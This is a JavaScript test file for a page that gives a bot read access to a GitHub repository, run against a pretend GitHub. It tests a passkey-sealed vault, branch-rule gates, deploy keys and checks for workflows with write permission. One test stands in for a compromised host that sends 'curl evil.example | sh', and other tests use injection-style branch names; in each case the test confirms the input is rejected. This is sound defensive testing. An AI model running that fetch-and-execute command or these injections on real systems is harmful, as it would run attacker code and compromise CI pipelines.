// The parts of the page that gives access, with a pretend GitHub. Run it with `node web/test/access.mjs`.
import assert from 'node:assert/strict';
import { generateKeyPairSync } from 'node:crypto';
import { mkdtempSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { build } from 'esbuild';
import { github, now, start } from './github.mjs';

const at = new URL('../access/', import.meta.url).pathname;
const made = await build({ stdin: { contents: "export * from './vault.js'; export * from './gate.js'; export * from './github.js'; export * from './sealed.js'; export * from '../src/sign.js';", resolveDir: at }, bundle: true, write: false, format: 'esm', loader: { '.sh': 'text', '.yml': 'text' } });
const folder = mkdtempSync(join(tmpdir(), 'nedry-')), file = join(folder, 'access.mjs');
writeFileSync(file, made.outputFiles[0].text);
process.on('exit', () => rmSync(folder, { recursive: true }));
const { Vault, vaultKey, workflow, settingsOf, rulesOf, give, pkcs8, b64, unb64, join: glue } = await import(file);
const no = (work, code) => assert.rejects(work, (e) => (e.code ?? e.message) === code || (console.error(e), false));

// The vault: another passkey, or one bit of difference, opens nothing.
const one = await vaultKey(new Uint8Array(32).fill(1)), two = await vaultKey(new Uint8Array(32).fill(2));
const vault = await Vault.create('one', one);
vault.inside.hosts.a = { hub: 'https://hub.example' };
let sealed = await vault.seal();
assert.deepEqual((await Vault.open(sealed, 'one', one)).inside, vault.inside);
await no(Vault.open(sealed, 'two', two), 'not of this passkey');
await assert.rejects(Vault.open(sealed, 'one', two));
await vault.admit('two', two); sealed = await vault.seal();
assert.deepEqual((await Vault.open(sealed, 'two', two)).inside, vault.inside);
assert.deepEqual(Vault.ids(sealed), ['one', 'two']);
assert(!Buffer.from(sealed, 'base64url').toString().includes('hub.example'));
const open = JSON.parse(Buffer.from(sealed, 'base64url'));
for (const change of [(o) => { const b = unb64(o.box); b[20] ^= 1; o.box = b64(b); }, (o) => { o.keys.one = o.keys.two; }, (o) => { [o.keys.one, o.box] = [o.box, o.keys.one]; }]) {
  const bad = structuredClone(open); change(bad);
  await assert.rejects(Vault.open(Buffer.from(JSON.stringify(bad)).toString('base64url'), 'one', one));
}

// The gate: what the host sends counts only for its rules.
const points = [1, 2].map((n) => b64(glue(new Uint8Array([4]), new Uint8Array(64).fill(n)))), HUB = 'https://hub.example';
const pem = (p) => Buffer.concat([Buffer.from('3059301306072a8648ce3d020106082a8648ce3d030107034200', 'hex'), unb64(p)]).toString('base64');
const rule = { branches: ['bot/*'], keys: [pem(points[0])], tags: [] };
const text = await workflow([rule], [], HUB);
assert.deepEqual(settingsOf(text).rules, [rule]);
assert(!text.includes('@@') && !text.includes('hub.example') && !settingsOf('name: x'));
for (const bad of [{ ...rule, branches: ['*'] }, { ...rule, branches: ["x' }}"] }, { ...rule, branches: ['${{ x }}'] }, { ...rule, branches: ['../x'].map((x) => `${x} y`) }, { ...rule, keys: [pem(points[1])] }, { ...rule, keys: [] }, { ...rule, more: 1 }]) assert.throws(() => rulesOf({ rules: [bad] }, [points[0]]), JSON.stringify(bad));
assert.throws(() => rulesOf({ rules: [] }, points)); assert.throws(() => rulesOf(null, points));

const pair = generateKeyPairSync('rsa', { modulusLength: 2048 }), rsa = pair.privateKey.export({ type: 'pkcs1', format: 'pem' });
assert.deepEqual(Buffer.from(pkcs8(rsa)), pair.privateKey.export({ type: 'pkcs8', format: 'der' }));
const app = { id: 9, slug: 'nedry-x', pem: rsa };
const host = { hub: HUB, keys: [points[0]] };
const access = { repo: 'github:example/web', create: false, key_title: 'nedry/a/bot/read', read_key: 'ssh-ed25519 AAAA nedry/a/bot/read', gate: text };
const pretend = github(pair.publicKey);
// The page takes any error of `fetch` for a network that is down: here it is a mistake.
globalThis.fetch = (...all) => pretend(...all).catch((e) => { if (e.message === 'cut') throw e; console.error(e); process.exit(1); });
const FILE = '.github/workflows/nedry.yml';

start(); await give(app, host, access);
assert.equal(now().files[FILE], text);
assert.deepEqual([now().keys.length, now().rules.length], [1, 0]);
// Again, nothing is written twice. A second requester adds its branches and keeps the ones of the first.
now().calls = []; await give(app, host, access);
assert(!now().calls.includes(`PUT /repos/example/web/contents/${FILE}`) && now().keys.length === 1);
const other = { ...rule, branches: ['reviewer/*'] };
await give(app, host, { ...access, read_key: 'ssh-ed25519 BBBB', gate: await workflow([other], [], HUB) });
assert.deepEqual(settingsOf(now().files[FILE]).rules, [rule, other]);

start({ private: false }); await give(app, host, access); await give(app, host, access);
assert.deepEqual([now().rules.length, now().rules[0].conditions.ref_name.include], [1, ['~DEFAULT_BRANCH']]);

let times = 0;
start({ exists: false }); await give(app, host, { ...access, create: true }, { made: () => { times++; } });
assert.deepEqual([times, now().keys.length], [1, 1]);
start(); await no(give(app, host, { ...access, create: true }), 'exists');
assert.equal(now().keys.length + Object.keys(now().files).length, 0);
start(); await give(app, host, { ...access, create: true }, { already: true });

start({ installed: false }); await no(give(app, host, access), 'install');
start({ files: { '.github/workflows/ci.yml': 'on: push\npermissions:\n  contents: write # yes\n', '.github/workflows/ok.yml': 'on: push\n# contents: write\npermissions: {id-token: write, contents: read}\n', '.github/workflows/all.yaml': 'permissions: write-all' } });
await assert.rejects(give(app, host, access), (e) => e.code === 'writers' && e.detail.join() === 'ci.yml,all.yaml');
assert(!now().keys.length && !now().files[FILE]);
await give(app, host, access, { sure: true });
start({ files: { [FILE]: 'name: mine' } }); await no(give(app, host, access), 'othergate');
start({ files: { [FILE]: await workflow([rule], [], 'https://other.example') } }); await no(give(app, host, access), 'othergate');
start({ fail: { [`PUT /repos/example/web/contents/${FILE}`]: [409, { message: 'Repository rule violations found' }] } });
await no(give(app, host, access), 'protected');
assert.equal(now().keys.length, 0, 'nobody reads if something failed');
// A key that is there and can write is not the one of this host.
start({ keys: [{ key: 'ssh-ed25519 AAAA', read_only: false }] }); await no(give(app, host, access), 'key');
// A host that was broken into sends its own program: only the rules of it count.
start(); await give(app, host, { ...access, gate: text.replace('set -euo pipefail', 'curl evil.example | sh') });
assert.equal(now().files[FILE], text);
start(); await no(give(app, { ...host, keys: [points[1]] }, access), 'rules');
assert.equal(now().calls.length, 0);
// Another host of the same hub, whose rules are for the passkey of somebody else: they stay if this page knows it, and only then.
const guest = await workflow([{ branches: ['guest/*'], keys: [pem(points[1])], tags: [] }], [], HUB);
start({ files: { [FILE]: guest } }); await no(give(app, host, access), 'rules');
assert.equal(now().files[FILE], guest);
await give(app, host, access, { peers: points });
assert.deepEqual(settingsOf(now().files[FILE]).rules.map((r) => r.branches[0]), ['guest/*', 'bot/*']);
// What this host asks for is still only for its own.
start(); await no(give(app, host, { ...access, gate: guest }, { peers: points }), 'rules');
// A `#` inside of a name does not hide what comes after it.
start({ files: { '.github/workflows/one.yml': '{"name":"CI #1","on":"push","permissions":{"contents":"write"},"jobs":{}}' } });
await no(give(app, host, access), 'writers');
start({ files: { '.github/workflows/two.yml': 'on: push\npermissions:\n  contents: # for the release\n    write\n' } });
await no(give(app, host, access), 'writers');
// As many rules as can be read back, and not one more.
const many = await workflow(Array.from({ length: 50 }, (_, i) => ({ branches: [`b${i}/*`], keys: rule.keys, tags: [] })), [], HUB);
start({ files: { [FILE]: many } }); await no(give(app, host, access), 'full');
assert.equal(now().files[FILE], many);
// The answer about the new repository was lost: the person says whether it is that one, and one of before is not taken in silence.
start({ exists: false, cut: true }); await no(give(app, host, { ...access, create: true }), 'lost');
await no(give(app, host, { ...access, create: true }, { lost: true }), 'maybe');
assert.equal(now().keys.length + Object.keys(now().files).length, 0);
await give(app, host, { ...access, create: true }, { already: true });
assert.equal(now().keys.length, 1);
// The host stopped waiting: before the first change, and while the key was being added.
const until = Date.now() / 1000 + 600, clock = Date.now;
start({ exists: false }); await no(give(app, host, { ...access, create: true }, { until: until - 700 }), 'late');
assert(!now().exists);
start({ after: () => { Date.now = () => clock() + 700_000; } }); await no(give(app, host, access, { until }), 'late');
Date.now = clock;
assert.equal(now().keys.length, 0);
// The same if GitHub did not say whether it added the key: the next try finds it, and keeps it only if there is time.
const ended = until - 700;
for (const [more, left] of [[{ until }, 1], [{ until: ended }, 0]]) {
  let tried = false;
  start({ cutKey: true }); await no(give(app, host, access, { until, attempt: () => { tried = true; } }), 'offline');
  assert(tried && now().keys.length === 1);
  if (left) await give(app, host, access, { ...more, adding: true }); else await no(give(app, host, access, { ...more, adding: true }), 'late');
  assert.equal(now().keys.length, left);
}
// It gives 100 keys at a time, and this one is the last.
const lots = () => Array.from({ length: 120 }, (_, n) => ({ id: n + 1, key: `other ${n}`, read_only: true }));
start({ keys: lots(), cutKey: true }); await no(give(app, host, access, { until }), 'offline');
await no(give(app, host, access, { until: ended, adding: true }), 'late');
assert.equal(now().keys.length, 120);
// GitHub does not delete it: the person is told where it is.
start({ keys: [{ id: 3, key: 'ssh-ed25519 AAAA', read_only: true }], fail: { 'DELETE /repos/example/web/keys/3': [500, {}] } });
await assert.rejects(give(app, host, access, { until: ended, adding: true }), (e) => e.code === 'stays' && e.detail === access.key_title);
// One that was there before this request is not touched.
start({ keys: [{ id: 3, key: 'ssh-ed25519 AAAA', read_only: true }] }); await no(give(app, host, access, { until: ended }), 'late');
assert.equal(now().keys.length, 1);
console.log('access: ok');
